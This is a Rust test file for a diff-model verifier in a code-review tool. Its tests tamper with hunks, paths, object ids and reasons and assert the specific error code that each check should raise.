//! Tests for `check_conservation`, the verifier for I1.
//!
//! The model it is handed may be tampered or hostile, so most tests here edit
//! a correct model and expect `Error::Conservation` with the stable code of the
//! check that should catch the edit. Asserting the code, and not only the
//! error, is what ties each test to one check: with the recompute still in
//! place, any tampering is caught somewhere, and a test that only expected
//! "an error" would not notice a check that had been removed.
//!
//! No test here runs git on a scenario outside `git_safe_scenarios` (R17b).
//! Registry loops only build models and check them, in process.

use std::cell::Cell;
use std::collections::BTreeSet;
use std::path::Path;
use std::sync::OnceLock;
use std::time::Duration;

use proptest::prelude::*;
use proptest::test_runner::{Config, FileFailurePersistence, TestRunner};
use review_core::model::{Model, ModelHunk};
use review_core::{
    ChangeKind, ContentKind, Error, Flag, Options, Repo, Tier, assign_ids, build_model,
    changed_paths, check_conservation, empty_hunk_file_identity, file_fingerprints,
    line_file_identity,
};
use review_testkit::{
    RepoBuilder, Scenario, git_changed_paths, git_safe_scenarios, hostile_tree_diff, many_renames,
    openable_scenarios, submodule_added, symlink_added, with_timeout,
};

/// Seeds of failing proptest cases are saved here and replayed first on every
/// run (#27). Commit the file when a failure adds a line to it. The path is
/// fixed at build time, so it does not depend on the directory of the run.
const REGRESSIONS: &str = concat!(
    env!("CARGO_MANIFEST_DIR"),
    "/proptest-regressions/conservation.txt"
);

// ---- helpers ----

fn numbered(tag: &str, n: usize, edits: &[usize]) -> Vec<u8> {
    (0..n)
        .map(|i| {
            if edits.contains(&i) {
                format!("{tag} EDITED {i}\n")
            } else {
                format!("{tag} line {i}\n")
            }
        })
        .collect::<String>()
        .into_bytes()
}

/// Files, by path order: `a.txt` (three line hunks), `added.txt`, `b.txt`,
/// `big.txt` (one hunk in 3000 lines), `blob.bin` (binary, one zero-line
/// hunk), `gone.txt` (deleted), `new_name.txt` (a pure rename, one zero-line
/// hunk).
fn fixture() -> Scenario {
    let mut repo = RepoBuilder::new();
    repo.write("a.txt", &numbered("a", 40, &[]));
    repo.write("b.txt", b"one\ntwo\nthree\n");
    repo.write("big.txt", &numbered("big", 3000, &[]));
    repo.write("old_name.txt", &numbered("old", 20, &[]));
    repo.write("blob.bin", b"\x00\x01\x02");
    repo.write("gone.txt", b"gone one\ngone two\n");
    // Never changes: a path the diff does not list.
    repo.write("bb.txt", b"unchanged\n");
    let base = repo.commit("base");
    repo.write("a.txt", &numbered("a", 40, &[5, 15, 30]));
    repo.write("b.txt", b"one\n2\nthree\n");
    repo.write("big.txt", &numbered("big", 3000, &[1500]));
    repo.remove("old_name.txt");
    repo.write("new_name.txt", &numbered("old", 20, &[]));
    repo.write("blob.bin", b"\x00\x01\x03");
    repo.remove("gone.txt");
    repo.write("added.txt", b"new one\nnew two\nnew three\n");
    let head = repo.commit("head");
    Scenario { repo, base, head }
}

fn shared() -> &'static (Scenario, Model) {
    static FIXTURE: OnceLock<(Scenario, Model)> = OnceLock::new();
    FIXTURE.get_or_init(|| {
        let s = fixture();
        let m = build(&s);
        (s, m)
    })
}

fn build_with(s: &Scenario, opts: &Options) -> Model {
    build_model(s.repo.path(), &s.base, &s.head, None, opts)
        .unwrap_or_else(|e| panic!("build_model: {e}"))
}

fn build(s: &Scenario) -> Model {
    build_with(s, &Options::default())
}

fn check_with(s: &Scenario, m: &Model, opts: &Options) -> Result<(), Error> {
    check_conservation(s.repo.path(), m, opts)
}

fn check(s: &Scenario, m: &Model) -> Result<(), Error> {
    check_with(s, m, &Options::default())
}

/// The stable code of a conservation failure: the first word of its message.
fn code_of(result: Result<(), Error>) -> String {
    match result {
        Err(Error::Conservation(message)) => message
            .split(' ')
            .next()
            .expect("a message has a first word")
            .to_owned(),
        other => panic!("expected a conservation failure, got {other:?}"),
    }
}

/// Edits a copy of the fixture's model.
fn tampered(f: impl FnOnce(&mut Model)) -> Model {
    let mut m = shared().1.clone();
    f(&mut m);
    m
}

/// Gives the model the cohorts that fit its hunks, nodes and edges, as a forger
/// who changed the hunks would: `graph_cohort` (R92) reads the cohorts from the
/// model alone and would refuse a model whose lists name hunks that are gone.
/// The tests that use it show what the recompute refuses once that check has
/// nothing to say.
fn refit(m: &mut Model) {
    let ids: Vec<&str> = m.hunks.iter().map(|h| h.id.as_str()).collect();
    m.cohorts = review_core::model::cohorts_of(&ids, &m.nodes, &m.edges);
}

fn assert_caught(m: &Model, expected: &str) {
    assert_eq!(code_of(check(&shared().0, m)), expected, "{m:#?}");
}

fn file_idx(m: &Model, path: &str) -> usize {
    m.files
        .iter()
        .position(|f| f.new_path.as_deref().or(f.old_path.as_deref()) == Some(path))
        .unwrap_or_else(|| panic!("no file {path:?}"))
}

/// A well-formed `not_analyzed` entry for the file with this path: its index,
/// its path bytes and the reason. Tests that tamper with the reasons use it, so
/// that the entry is right in every other way.
fn claim(
    m: &Model,
    path: &str,
    reason: review_core::model::Reason,
) -> review_core::model::NotAnalyzed {
    let file = file_idx(m, path);
    let f = &m.files[file];
    review_core::model::NotAnalyzed {
        file,
        path: path.into(),
        path_bytes_hex: f
            .new_path_bytes_hex
            .clone()
            .or_else(|| f.old_path_bytes_hex.clone())
            .expect("a path"),
        reason,
    }
}

/// Positions in `m.hunks` of the hunks of file `file`.
fn hunk_positions(m: &Model, file: usize) -> Vec<usize> {
    (0..m.hunks.len())
        .filter(|&i| m.hunks[i].file == file)
        .collect()
}

fn is_zero(h: &ModelHunk) -> bool {
    (h.old_start, h.old_len, h.new_start, h.new_len) == (0, 0, 0, 0)
}

/// Removes a file and its hunks, and renumbers the hunks after it.
fn remove_file(m: &mut Model, idx: usize) {
    m.files.remove(idx);
    m.hunks.retain(|h| h.file != idx);
    for h in &mut m.hunks {
        if h.file > idx {
            h.file -= 1;
        }
    }
}

fn unhex(s: &str) -> Vec<u8> {
    (0..s.len())
        .step_by(2)
        .map(|i| u8::from_str_radix(&s[i..i + 2], 16).expect("not hex"))
        .collect()
}

/// Old and new path bytes named by the model's files.
fn model_paths(m: &Model) -> BTreeSet<Vec<u8>> {
    m.files
        .iter()
        .flat_map(|f| [&f.old_path_bytes_hex, &f.new_path_bytes_hex])
        .flatten()
        .map(|h| unhex(h))
        .collect()
}

// ---- the fixture itself ----

#[test]
fn the_untampered_fixture_passes() {
    let (s, m) = shared();
    // The tamper tests rely on this shape.
    let a = file_idx(m, "a.txt");
    assert_eq!(hunk_positions(m, a).len(), 3);
    assert_eq!(hunk_positions(m, file_idx(m, "big.txt")).len(), 1);
    for zero in ["blob.bin", "new_name.txt"] {
        let at = hunk_positions(m, file_idx(m, zero));
        assert_eq!(at.len(), 1, "{zero}");
        assert!(is_zero(&m.hunks[at[0]]), "{zero}");
    }
    assert_eq!(m.files.len(), 7);
    check(s, m).expect("the fixture conserves");
}

// ---- every scenario ----

/// Every scenario `Repo::open` accepts, except `unrelated` (no merge base, so
/// no model). The traps are included, `poisoned` too: building and checking
/// use gix only, no git runs, so they may be opened (R17b).
fn each_scenario(mut f: impl FnMut(&str, &Scenario)) -> usize {
    let mut seen = 0;
    for (name, s) in openable_scenarios() {
        if name == "unrelated" {
            continue;
        }
        f(name, &s);
        seen += 1;
    }
    seen
}

#[test]
fn every_scenario_conserves() {
    let seen = each_scenario(|name, s| {
        let m = build(s);
        check(s, &m).unwrap_or_else(|e| panic!("{name}: {e}"));
    });
    assert!(seen >= 30, "only {seen} scenarios checked");
}

#[test]
fn every_scenario_conserves_under_small_caps() {
    // Degraded models (too large, hunk cap) conserve too, and zero-line hunks
    // outnumber the cap.
    let opts = Options {
        max_blob_bytes: 10,
        max_hunks: 2,
        ..Options::default()
    };
    let seen = each_scenario(|name, s| {
        let m = build_with(s, &opts);
        check_with(s, &m, &opts).unwrap_or_else(|e| panic!("{name}: {e}"));
    });
    assert!(seen >= 30, "only {seen} scenarios checked");
}

#[test]
fn checking_a_model_runs_nothing_in_the_trap() {
    let (_, s) = openable_scenarios()
        .into_iter()
        .find(|(n, _)| *n == "config_trap")
        .expect("config_trap is registered");
    let m = build(&s);
    check(&s, &m).expect("conserves");
    assert!(!s.repo.path().join(review_testkit::TRAP_SENTINEL).exists());
}

#[test]
fn check_on_empty_model_passes() {
    let mut repo = RepoBuilder::new();
    repo.write("a.txt", b"one\n");
    let only = repo.commit("only");
    let s = Scenario {
        repo,
        base: only.clone(),
        head: only,
    };
    let m = build(&s);
    assert!(m.files.is_empty() && m.hunks.is_empty());
    check(&s, &m).expect("an empty model conserves an empty diff");
    // An empty model does not conserve a real diff.
    let empty = tampered(|m| {
        m.files.clear();
        m.hunks.clear();
    });
    assert_caught(&empty, "path_set");
}

#[test]
fn recorded_revisions_are_used_not_refs() {
    let mut repo = RepoBuilder::new();
    repo.write("a.txt", &numbered("a", 10, &[]));
    let base = repo.commit("base");
    repo.git(&["checkout", "--quiet", "-b", "feature"]);
    repo.write("a.txt", &numbered("a", 10, &[4]));
    let head = repo.commit("edit");
    let s = Scenario {
        repo,
        base: "main".into(),
        head: "feature".into(),
    };
    let m = build(&s);
    assert_eq!(m.revisions.head, head);
    check(&s, &m).expect("conserves");

    // Move both refs. A build by name now gives a different model, and the
    // check still passes against the revisions the model recorded.
    let s = s;
    s.repo.git(&["update-ref", "refs/heads/feature", &base]);
    let moved = build(&s);
    assert!(moved.files.is_empty());
    assert_ne!(moved, m);
    check(&s, &m).expect("the recorded revisions decide, not the refs");
}

#[test]
fn explicit_rules_model_conserves() {
    // `rules` names a commit that is not `base`.
    let (s, m0) = shared();
    let explicit = build_model(
        s.repo.path(),
        &s.base,
        &s.head,
        Some(&s.head),
        &Options::default(),
    )
    .expect("build");
    assert!(explicit.rules.explicit);
    // R41: the rules commit, then the merge base, then `base` (without repeats).
    let mut expected = vec![s.head.clone()];
    for oid in [&explicit.revisions.merge_base, &s.base] {
        if !expected.contains(oid) {
            expected.push(oid.clone());
        }
    }
    assert_eq!(explicit.rules.oids, expected);
    check(s, &explicit).expect("conserves");
    // Claiming the rules were not explicit is caught by the rule-sources check
    // (R41), which now runs before the recompute: the oids are the explicit ones.
    let mut lie = explicit.clone();
    lie.rules.explicit = false;
    assert_eq!(code_of(check(s, &lie)), "rules_oids");
    // Naming `base` as the rules commit is a valid model of its own, and says so.
    let named_base = build_model(
        s.repo.path(),
        &s.base,
        &s.head,
        Some(&s.base),
        &Options::default(),
    )
    .expect("build");
    assert_ne!(&named_base, m0);
    check(s, &named_base).expect("conserves");
    // The default model with the flag flipped is that model, and is not the default.
    let mut flipped = m0.clone();
    flipped.rules.explicit = true;
    assert_eq!(flipped, named_base);
}

#[test]
fn ids_and_fingerprints_equal_recomputation() {
    // (f): recomputed from the blobs, not taken from the model.
    let (s, m) = shared();
    let repo = Repo::open(s.repo.path()).expect("open");
    let mut hunks_seen = 0;
    for (i, f) in m.files.iter().enumerate() {
        let at = hunk_positions(m, i);
        if at.iter().any(|&p| is_zero(&m.hunks[p])) {
            continue;
        }
        let read = |hex: &Option<String>| match hex {
            Some(h) => repo
                .read_blob(gix::ObjectId::from_hex(h.as_bytes()).expect("oid"))
                .expect("blob"),
            None => Vec::new(),
        };
        let (old, new) = (read(&f.old_oid), read(&f.new_oid));
        let hunks: Vec<review_core::LineHunk> = at
            .iter()
            .map(|&p| review_core::LineHunk {
                old_start: m.hunks[p].old_start,
                old_len: m.hunks[p].old_len,
                new_start: m.hunks[p].new_start,
                new_len: m.hunks[p].new_len,
            })
            .collect();
        let mode = |s: &Option<String>| s.as_ref().map(|s| u32::from_str_radix(s, 8).unwrap());
        let identity = line_file_identity(mode(&f.old_mode), mode(&f.new_mode));
        let old_path = f.old_path_bytes_hex.as_deref().map(unhex);
        let new_path = f.new_path_bytes_hex.as_deref().map(unhex);
        let fingerprints = file_fingerprints(
            &old,
            &new,
            &hunks,
            old_path.as_deref(),
            new_path.as_deref(),
            &identity,
        );
        let ids = assign_ids(&fingerprints);
        for (k, &p) in at.iter().enumerate() {
            assert_eq!(m.hunks[p].fingerprint, fingerprints[k]);
            assert_eq!(m.hunks[p].id, ids[k]);
            hunks_seen += 1;
        }
    }
    assert!(hunks_seen >= 6, "{hunks_seen}");
}

// ---- path set (tree completeness) ----

#[test]
fn path_set_matches_git() {
    let mut compared = 0;
    let mut renames = 0;
    for (name, s) in git_safe_scenarios() {
        if name == "unrelated" {
            continue;
        }
        let m = build(&s);
        // The model is the diff from the merge base to head.
        let git = git_changed_paths(s.repo.path(), &m.revisions.merge_base, &m.revisions.head);
        assert_eq!(model_paths(&m), git, "{name}");
        // The helper the check uses agrees with the model and with git.
        let repo = Repo::open(s.repo.path()).expect("open");
        let (mb, head) = (
            gix::ObjectId::from_hex(m.revisions.merge_base.as_bytes()).unwrap(),
            gix::ObjectId::from_hex(m.revisions.head.as_bytes()).unwrap(),
        );
        assert_eq!(
            changed_paths(&repo, mb, head, &Options::default()).expect("paths"),
            git,
            "{name}"
        );
        renames += m.files.iter().filter(|f| f.status == "renamed").count();
        compared += 1;
    }
    assert!(compared >= 30, "only {compared} scenarios compared");
    assert!(
        renames >= 3,
        "the scenarios hold too few renames: {renames}"
    );
}

#[test]
fn missing_path_is_caught() {
    // Each remaining file still reconstructs: only completeness can notice.
    for path in ["b.txt", "new_name.txt", "blob.bin", "gone.txt"] {
        let m = tampered(|m| {
            let i = file_idx(m, path);
            remove_file(m, i);
        });
        assert_caught(&m, "path_set");
    }
}

#[test]
fn path_set_swap_at_equal_count_is_caught() {
    // One changed path is swapped for a path that did not change, so the model
    // names as many paths as the diff lists, and not the same ones. The unit
    // keeps its place in the sort order (`bb.txt` sorts where `b.txt` did), so
    // the structure checks pass: only comparing the sets can tell.
    let m = tampered(|m| {
        let i = file_idx(m, "b.txt");
        let f = &mut m.files[i];
        f.old_path = Some("bb.txt".into());
        f.new_path = Some("bb.txt".into());
        // "bb.txt", as exact bytes.
        f.old_path_bytes_hex = Some("62622e747874".into());
        f.new_path_bytes_hex = Some("62622e747874".into());
    });
    assert_eq!(
        model_paths(&m).len(),
        model_paths(&shared().1).len(),
        "the swap keeps the count"
    );
    assert_caught(&m, "path_set");
}

#[test]
fn dropped_file_unit_is_caught() {
    // The file goes and its hunks stay: the last file's hunk now points past
    // the list.
    let m = tampered(|m| {
        m.files.pop();
    });
    assert_caught(&m, "hunk_file_range");
    // Dropping the unit from the middle leaves hunks that name the wrong file
    // or none, and the check cannot be satisfied.
    let m = tampered(|m| {
        let i = file_idx(m, "b.txt");
        m.files.remove(i);
    });
    check(&shared().0, &m).expect_err("a dropped unit is caught");
}

#[test]
fn an_extra_path_is_caught() {
    let m = tampered(|m| {
        let mut extra = m.files[file_idx(m, "blob.bin")].clone();
        extra.old_path = Some("zzz.bin".into());
        extra.new_path = Some("zzz.bin".into());
        extra.old_path_bytes_hex = Some("7a7a7a2e62696e".into());
        extra.new_path_bytes_hex = Some("7a7a7a2e62696e".into());
        let at = m.files.len();
        m.files.push(extra);
        let mut hunk = m.hunks[hunk_positions(m, file_idx(m, "blob.bin"))[0]].clone();
        hunk.file = at;
        hunk.id = "f".repeat(64);
        m.hunks.push(hunk);
    });
    assert_caught(&m, "path_set");
}

#[test]
fn a_path_in_two_files_is_caught() {
    let m = tampered(|m| {
        let i = file_idx(m, "blob.bin");
        let copy = m.files[i].clone();
        m.files.insert(i + 1, copy);
        let mut hunk = m.hunks[hunk_positions(m, i)[0]].clone();
        hunk.id = "e".repeat(64);
        for h in &mut m.hunks {
            if h.file > i {
                h.file += 1;
            }
        }
        hunk.file = i + 1;
        let at = m.hunks.iter().position(|h| h.file > i + 1).unwrap();
        m.hunks.insert(at, hunk);
    });
    assert_caught(&m, "path_duplicate");
}

#[test]
fn unsorted_files_are_caught() {
    let m = tampered(|m| {
        let (a, b) = (file_idx(m, "a.txt"), file_idx(m, "b.txt"));
        m.files.swap(a, b);
        for h in &mut m.hunks {
            if h.file == a {
                h.file = b;
            } else if h.file == b {
                h.file = a;
            }
        }
        m.hunks.sort_by_key(|h| (h.file, h.old_start));
    });
    assert_caught(&m, "files_unsorted");
}

#[test]
fn a_path_that_is_not_hex_is_caught() {
    for bad in ["zz", "abc", "ABCD"] {
        let m = tampered(|m| {
            let i = file_idx(m, "b.txt");
            m.files[i].new_path_bytes_hex = Some(bad.into());
        });
        assert_caught(&m, "path_hex");
    }
}

// ---- hunks that do not add up ----

#[test]
fn dropped_hunk_is_caught() {
    let m = tampered(|m| {
        let at = hunk_positions(m, file_idx(m, "a.txt"));
        m.hunks.remove(at[1]);
    });
    assert_caught(&m, "reconstruct");
    // Dropping the only hunk of a file leaves it with none.
    let m = tampered(|m| {
        let at = hunk_positions(m, file_idx(m, "b.txt"));
        m.hunks.remove(at[0]);
    });
    assert_caught(&m, "hunk_missing");
}

#[test]
fn shifted_range_is_caught() {
    // Both sides move by one line: the hunks are well formed and say the wrong thing.
    let m = tampered(|m| {
        let at = hunk_positions(m, file_idx(m, "a.txt"));
        m.hunks[at[1]].old_start += 1;
        m.hunks[at[1]].new_start += 1;
    });
    assert_caught(&m, "reconstruct");
    // One side moves: the unchanged lines between hunks no longer agree.
    let m = tampered(|m| {
        let at = hunk_positions(m, file_idx(m, "a.txt"));
        m.hunks[at[1]].new_start += 1;
    });
    assert_caught(&m, "hunk_shift");
}

#[test]
fn overlapping_hunks_are_caught() {
    let m = tampered(|m| {
        let at = hunk_positions(m, file_idx(m, "a.txt"));
        m.hunks[at[2]].old_start = m.hunks[at[1]].old_start;
        m.hunks[at[2]].new_start = m.hunks[at[1]].new_start;
    });
    assert_caught(&m, "hunk_overlap");
}

#[test]
fn inflated_hunk_is_rejected_without_growth() {
    for (old_len, new_len) in [(1, 10_000_000), (10_000_000, 1), (1, usize::MAX / 2)] {
        let m = tampered(|m| {
            let at = hunk_positions(m, file_idx(m, "big.txt"));
            m.hunks[at[0]].old_len = old_len;
            m.hunks[at[0]].new_len = new_len;
        });
        // Measured: this test and the next one take 0.15 s together, with
        // the fixture build. An allocation sized by the inflated length would
        // take far longer or abort, so a 20 s limit is generous.
        with_timeout(Duration::from_secs(20), "inflated hunk", move || {
            assert_caught(&m, "hunk_range");
        });
    }
}

#[test]
fn repeated_hunk_is_rejected_without_growth() {
    // 1000 copies of one hunk, each with its own id so that the duplicate-id
    // check does not stop them first. Applied without validation they would
    // emit 1000 times the new text. The unit test in `verify.rs` also counts
    // that `apply_hunks` is never called on them.
    let m = tampered(|m| {
        let at = hunk_positions(m, file_idx(m, "big.txt"));
        let original = m.hunks[at[0]].clone();
        let copies: Vec<ModelHunk> = (0..1000)
            .map(|i| ModelHunk {
                id: format!("{i:064x}"),
                ..original.clone()
            })
            .collect();
        m.hunks.splice(at[0]..=at[0], copies);
    });
    // Measured: see the test above. The limit fails a run that applies the
    // copies instead of stalling it.
    with_timeout(Duration::from_secs(20), "repeated hunk", move || {
        assert_caught(&m, "hunk_overlap");
    });
    // The same with a pure insertion, which does not overlap on the old side.
    let m = tampered(|m| {
        let at = hunk_positions(m, file_idx(m, "added.txt"));
        let original = m.hunks[at[0]].clone();
        let copies: Vec<ModelHunk> = (0..1000)
            .map(|i| ModelHunk {
                id: format!("{i:064x}"),
                ..original.clone()
            })
            .collect();
        m.hunks.splice(at[0]..=at[0], copies);
    });
    with_timeout(Duration::from_secs(20), "repeated insertion", move || {
        assert_caught(&m, "hunk_overlap");
    });
}

#[test]
fn usize_max_hunk_is_rejected() {
    let edits: [fn(&mut ModelHunk); 6] = [
        |h| h.old_start = usize::MAX,
        |h| h.old_len = usize::MAX,
        |h| h.new_start = usize::MAX,
        |h| h.new_len = usize::MAX,
        |h| {
            h.old_start = usize::MAX;
            h.old_len = usize::MAX;
        },
        |h| {
            h.new_start = usize::MAX - 1;
            h.new_len = 2;
        },
    ];
    for edit in edits {
        let m = tampered(|m| {
            let at = hunk_positions(m, file_idx(m, "b.txt"));
            edit(&mut m.hunks[at[0]]);
        });
        assert_caught(&m, "hunk_range");
    }
}

#[test]
fn an_out_of_range_hunk_is_rejected() {
    // b.txt has 3 lines: a hunk may end at line 3 and not past it.
    let at_end = tampered(|m| {
        let at = hunk_positions(m, file_idx(m, "b.txt"));
        m.hunks[at[0]].old_start = 2;
        m.hunks[at[0]].new_start = 2;
    });
    assert_ne!(code_of(check(&shared().0, &at_end)), "hunk_range");
    for (start, old_len, new_len) in [(3usize, 1usize, 1usize), (2, 2, 2), (4, 0, 1), (0, 1, 4)] {
        let m = tampered(|m| {
            let at = hunk_positions(m, file_idx(m, "b.txt"));
            m.hunks[at[0]].old_start = start;
            m.hunks[at[0]].old_len = old_len;
            m.hunks[at[0]].new_start = start;
            m.hunks[at[0]].new_len = new_len;
        });
        assert_caught(&m, "hunk_range");
    }
}

#[test]
fn hunk_count_over_cap_is_rejected_by_line_hunks_only() {
    let s = many_renames();
    let default = Options::default();
    let full = build_with(&s, &default);
    let line_hunks = full.hunks.iter().filter(|h| !is_zero(h)).count();
    assert!(line_hunks >= 6, "{line_hunks}");

    // More line hunks than the cap.
    let strict = Options {
        max_hunks: line_hunks - 1,
        ..default.clone()
    };
    assert_eq!(code_of(check_with(&s, &full, &strict)), "hunk_count");

    // Zero-line hunks are not counted: a model degraded by a small cap has
    // more of them than the cap, and conserves.
    let small = Options {
        max_hunks: 2,
        ..default
    };
    let degraded = build_with(&s, &small);
    let zero = degraded.hunks.iter().filter(|h| is_zero(h)).count();
    let line = degraded.hunks.len() - zero;
    assert!(line <= 2 && zero > 2, "line {line}, zero {zero}");
    check_with(&s, &degraded, &small).expect("zero-line hunks are not bounded by max_hunks");

    // A model with line hunks past the cap is refused before any blob is read.
    let mut inflated = degraded.clone();
    inflated.hunks.extend(full.hunks.iter().cloned());
    assert_eq!(code_of(check_with(&s, &inflated, &small)), "hunk_count");
}

#[test]
fn zero_line_hunk_rules_are_enforced() {
    // A file with line hunks that also has a zero-line hunk.
    let m = tampered(|m| {
        let a = file_idx(m, "a.txt");
        let at = hunk_positions(m, a);
        let mut zero = m.hunks[at[0]].clone();
        zero.old_start = 0;
        zero.old_len = 0;
        zero.new_start = 0;
        zero.new_len = 0;
        zero.id = "d".repeat(64);
        m.hunks.insert(at[0], zero);
    });
    assert_caught(&m, "hunk_zero_mix");
    // A binary file with no hunk at all.
    let m = tampered(|m| {
        let at = hunk_positions(m, file_idx(m, "blob.bin"));
        m.hunks.remove(at[0]);
    });
    assert_caught(&m, "hunk_missing");
    // A binary file with two zero-line hunks.
    let m = tampered(|m| {
        let at = hunk_positions(m, file_idx(m, "blob.bin"));
        let mut twin = m.hunks[at[0]].clone();
        twin.id = "c".repeat(64);
        m.hunks.insert(at[0] + 1, twin);
    });
    assert_caught(&m, "hunk_zero_mix");
}

#[test]
fn a_line_hunk_on_a_binary_file_is_caught() {
    // Both blobs are one line long, so the hunk reconstructs byte for byte.
    // Only the recompute knows the file is not analyzed. The flag is the one the
    // verifier finds in the line (its bytes are control characters), so that the
    // model is consistent with the blobs in every other way.
    let m = tampered(|m| {
        let at = hunk_positions(m, file_idx(m, "blob.bin"));
        m.hunks[at[0]].old_len = 1;
        m.hunks[at[0]].new_len = 1;
        m.hunks[at[0]].flags = vec![Flag::Control];
    });
    assert_caught(&m, "recompute");
}

#[test]
fn line_hunks_on_a_symlink_or_a_submodule_are_rejected() {
    for s in [symlink_added(), submodule_added()] {
        let mut m = build(&s);
        let at = m.hunks.len() - 1;
        assert!(is_zero(&m.hunks[at]));
        // The added entry now claims one line.
        m.hunks[at].new_len = 1;
        assert_eq!(code_of(check(&s, &m)), "special_file");
    }
}

#[test]
fn file_index_out_of_range_is_caught() {
    for bad in [shared().1.files.len(), usize::MAX] {
        let m = tampered(|m| {
            m.hunks[0].file = bad;
        });
        assert_caught(&m, "hunk_file_range");
    }
}

#[test]
fn unsorted_hunks_are_caught() {
    let m = tampered(|m| {
        let at = hunk_positions(m, file_idx(m, "a.txt"));
        m.hunks.swap(at[0], at[2]);
    });
    assert_caught(&m, "hunk_order");
    let m = tampered(|m| {
        let (a, b) = (
            hunk_positions(m, file_idx(m, "a.txt"))[0],
            hunk_positions(m, file_idx(m, "b.txt"))[0],
        );
        m.hunks.swap(a, b);
    });
    assert_caught(&m, "hunk_order");
}

#[test]
fn duplicate_hunk_id_is_caught() {
    // One hunk is duplicated and another dropped: the count is the same.
    let m = tampered(|m| {
        let a = hunk_positions(m, file_idx(m, "a.txt"));
        let before = m.hunks.len();
        m.hunks[a[1]].id = m.hunks[a[0]].id.clone();
        assert_eq!(m.hunks.len(), before);
    });
    assert_caught(&m, "hunk_duplicate_id");
    // The same id in two files.
    let m = tampered(|m| {
        let (a, b) = (
            hunk_positions(m, file_idx(m, "a.txt"))[0],
            hunk_positions(m, file_idx(m, "b.txt"))[0],
        );
        m.hunks[b].id = m.hunks[a].id.clone();
    });
    assert_caught(&m, "hunk_duplicate_id");
}

// ---- oids ----

#[test]
fn edited_oid_is_caught() {
    // A renamed file has one zero-line hunk. Each oid is compared with the
    // tree's own, before anything is read (F4): an edited oid is caught
    // as `oid_mismatch`, on one side or on both. (They were `zero_line_changed`
    // and `recompute` before: the bytes read or the recompute caught them.)
    let other = shared().1.files[file_idx(&shared().1, "b.txt")]
        .new_oid
        .clone();
    for field in 0..2 {
        let m = tampered(|m| {
            let i = file_idx(m, "new_name.txt");
            match field {
                0 => m.files[i].old_oid = other.clone(),
                _ => m.files[i].new_oid = other.clone(),
            }
        });
        assert_caught(&m, "oid_mismatch");
    }
    let m = tampered(|m| {
        let i = file_idx(m, "new_name.txt");
        m.files[i].old_oid = other.clone();
        m.files[i].new_oid = other.clone();
    });
    assert_caught(&m, "oid_mismatch");
}

/// Replaces the hunks of a file with the one zero-line hunk the engine writes
/// for a file with no line changes, with its fingerprint and id computed the
/// way `build_model` computes them. The result is what an engine that wrongly
/// found no line changes would build, so the recompute agrees with it.
fn make_zero_line(m: &mut Model, path: &str) {
    let i = file_idx(m, path);
    let f = m.files[i].clone();
    let mode = |s: &Option<String>| s.as_ref().map(|s| u32::from_str_radix(s, 8).unwrap());
    let identity = empty_hunk_file_identity(
        mode(&f.old_mode),
        mode(&f.new_mode),
        f.old_oid.as_deref(),
        f.new_oid.as_deref(),
    );
    let zero = review_core::LineHunk {
        old_start: 0,
        old_len: 0,
        new_start: 0,
        new_len: 0,
    };
    let old_path = f.old_path_bytes_hex.as_deref().map(unhex);
    let new_path = f.new_path_bytes_hex.as_deref().map(unhex);
    let fingerprint = file_fingerprints(
        &[],
        &[],
        &[zero],
        old_path.as_deref(),
        new_path.as_deref(),
        &identity,
    )
    .remove(0);
    let id = assign_ids(std::slice::from_ref(&fingerprint)).remove(0);
    let at = hunk_positions(m, i)[0];
    // The file keeps its tier, content kind and flags.
    let (tier, content_kind) = (m.hunks[at].tier, m.hunks[at].content_kind);
    let flags = m.hunks[at].flags.clone();
    m.hunks.retain(|h| h.file != i);
    m.hunks.insert(
        at,
        ModelHunk {
            id,
            fingerprint,
            file: i,
            old_start: 0,
            old_len: 0,
            new_start: 0,
            new_len: 0,
            change_kind: review_core::ChangeKind::Edit,
            content_kind,
            tier,
            flags,
            confidence_milli: None,
        },
    );
}

#[test]
fn a_changed_text_file_with_a_zero_line_hunk_is_caught() {
    // A deleted file, an added file and a modified one, each given the zero-line
    // hunk of a file with no changes, and no reason in `not_analyzed`. This is
    // what an engine that dropped the line diff for such a file would build
    // (the model is self-consistent), so only a read of the two sides can tell.
    for path in ["gone.txt", "added.txt", "b.txt"] {
        let m = tampered(|m| make_zero_line(m, path));
        assert_caught(&m, "zero_line_changed");
    }
}

#[test]
fn an_equal_length_edit_with_a_zero_line_hunk_is_caught() {
    // The bytes differ and the length does not, so a check that compared sizes
    // would pass it. Built like the cases above: the model an engine would build
    // if it dropped the line diff for this file.
    let mut repo = RepoBuilder::new();
    repo.write("f.txt", b"abc\n");
    let base = repo.commit("base");
    repo.write("f.txt", b"abd\n");
    let head = repo.commit("head");
    let s = Scenario { repo, base, head };

    // Control: with its line hunk the file conserves.
    let m = build(&s);
    assert_eq!(m.hunks.len(), 1);
    assert!(!is_zero(&m.hunks[0]));
    check(&s, &m).expect("an equal-length edit with its line hunk conserves");

    let mut lie = m.clone();
    make_zero_line(&mut lie, "f.txt");
    assert_eq!(code_of(check(&s, &lie)), "zero_line_changed");
}

/// R34. A model with lying entries conserves. The verifier tells a lying entry
/// from the repository (the kind of the object the tree names), not from the
/// model: a model that leaves out `bad_object` is not refused by the per-file
/// check, which accepts the zero-line hunk, but by the recompute. And a model
/// that claims `bad_object` for a file that is honest gets no excuse.
#[test]
fn lying_entries_conserve_and_the_verifier_finds_the_lie_itself() {
    use review_core::model::Reason;
    let s = hostile_tree_diff();
    let m = build(&s);
    check(&s, &m).expect("a model with lying entries conserves");
    let opts = Options::default();

    // The reason is not in the model: the per-file check did not need it, so
    // the first thing to refuse the model is the recompute.
    let mut no_reason = m.clone();
    no_reason
        .not_analyzed
        .retain(|n| n.reason != Reason::BadObject);
    assert_eq!(code_of(check_with(&s, &no_reason, &opts)), "recompute");

    // The wrong reason does not stand in for it.
    let mut other = m.clone();
    for n in &mut other.not_analyzed {
        n.reason = Reason::Binary;
    }
    assert_eq!(code_of(check_with(&s, &other, &opts)), "recompute");

    // `bad_object` on an honest text file, given its zero-line hunk, is no
    // excuse: the bytes differ and the object is a blob.
    let mut claim_model = m.clone();
    make_zero_line(&mut claim_model, "a_ok.txt");
    let entry = claim(&claim_model, "a_ok.txt", Reason::BadObject);
    claim_model.not_analyzed.push(entry);
    assert_eq!(
        code_of(check_with(&s, &claim_model, &opts)),
        "zero_line_changed"
    );

    // A lying file with line hunks is refused: there is nothing to read.
    let mut hunks = m.clone();
    let i = file_idx(&hunks, "fake_blob");
    let at = hunks.hunks.iter().position(|h| h.file == i).unwrap();
    hunks.hunks[at].new_len = 1;
    assert_eq!(code_of(check_with(&s, &hunks, &opts)), "blob_unreadable");
}

#[test]
